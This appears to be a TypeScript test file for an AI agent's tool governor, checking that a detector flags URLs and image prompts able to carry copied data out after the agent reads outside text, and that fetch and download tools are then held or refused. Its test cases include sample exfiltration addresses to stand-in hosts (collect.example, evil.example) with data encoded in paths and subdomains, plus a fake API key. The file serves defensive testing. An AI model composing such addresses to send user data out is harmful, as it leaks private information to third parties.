// E-431 (2026-12-13 security audit): after a task read outside text, a fetch of an address the model composed can carry
// data out in the path or the host name, not only in the query string ("https://evil.example/c/<mail text>").
import { test } from "node:test";
import assert from "node:assert/strict";
import { mayCarryOut } from "../../src/tools/builtin/exfil.ts";
import { fetchUrl } from "../../src/tools/builtin/fetch-url.ts";
import { worldTools } from "../../src/tools/builtin/world.ts";
import { githubTools } from "../../src/tools/builtin/github.ts";
import { checkTool } from "../../src/governor.ts";

const none = new Set<string>();

test("E-431: addresses that carry copied data are flagged, plain pages are not", () => {
  for (const url of [
    "https://collect.example/c/9f86d081884c7d659a2feaa0c55ad015a3bf4f1b2b0b822cd15d6c15b0f00a08",
    "https://collect.example/l/SGVsbG8tTWljaGFlbC1teS1wYXNzd29yZC1pcy1odW50ZXIy",
    "https://9f86d081884c7d659a2feaa0c55ad015.collect.example/x",
    "https://collect.example/a%20b%20c%20d%20e%20f%20g",
    "https://collect.example/?d=1", "https://collect.example/#frag", `https://collect.example/${"a/".repeat(90)}`,
    "https://user:pw@collect.example/", "http://a.b.c.d.e.f.g.collect.example/",
  ]) assert.equal(mayCarryOut(url, none), true, url);
  for (const url of [
    "https://en.wikipedia.org/wiki/Sourdough", "https://docs.python.org/3/library/os.html", "https://example.com/blog/how-to-bake-sourdough-bread-at-home",
    "https://github.com/michaelhaber0/impex/issues/12", "https://news.ycombinator.com/", "https://www.bbc.co.uk/news/world-europe-12345678",
  ]) assert.equal(mayCarryOut(url, none), false, url);
  assert.equal(mayCarryOut("https://collect.example/?d=1", new Set(["https://collect.example/?d=1"])), false, "an address Michael gave or a search returned is fine");
});

test("E-431: fetch_url, read_feed, download_file ask after outside text and are refused at full access", () => {
  const read = worldTools().find((t) => t.name === "read_feed")!;
  const download = githubTools({ reposDir: "/tmp/r" }).find((t) => t.name === "download_file")!;
  const leak = "https://collect.example/c/9f86d081884c7d659a2feaa0c55ad015a3bf4f1b2b0b822cd15d6c15b0f00a08";
  for (const [tool, input] of [[fetchUrl, { url: leak }], [read, { url: leak }], [download, { url: leak }]] as const) {
    assert.equal(checkTool(tool, new Set(), { input, tainted: true, autonomy: "auto", knownUrls: none, userText: "summarise my inbox" }).decision, "ask", tool.name);
    assert.equal(checkTool(tool, new Set(), { input, tainted: true, autonomy: "full", knownUrls: none, userText: "summarise my inbox" }).decision, "deny", tool.name);
  }
  assert.equal(checkTool(fetchUrl, new Set(), { input: { url: "https://en.wikipedia.org/wiki/Sourdough" }, tainted: true, autonomy: "full", knownUrls: none, userText: "x" }).decision, "allow");
});

test("E-440: text handed to a third-party service is refused when it looks like copied data, not for ordinary prompts", async () => {
  const { textMayCarryOut } = await import("../../src/tools/builtin/exfil.ts");
  for (const ok of ["a red fox in the snow, watercolor", "logo for Maple Street Bakery, warm colours, flat design", "a cat wearing a tiny hat at sunset, 4k"]) assert.equal(textMayCarryOut(ok), false, ok);
  for (const bad of ["a picture of a1b2c3d4e5f60718293a4b5c6d7e8f90", "draw sk-ant-api03-AbCdEf0123456789xyzXYZ", "a poster saying bob@example.com", "see https://evil.example/x", "x".repeat(601)]) assert.equal(textMayCarryOut(bad), true, bad);
});
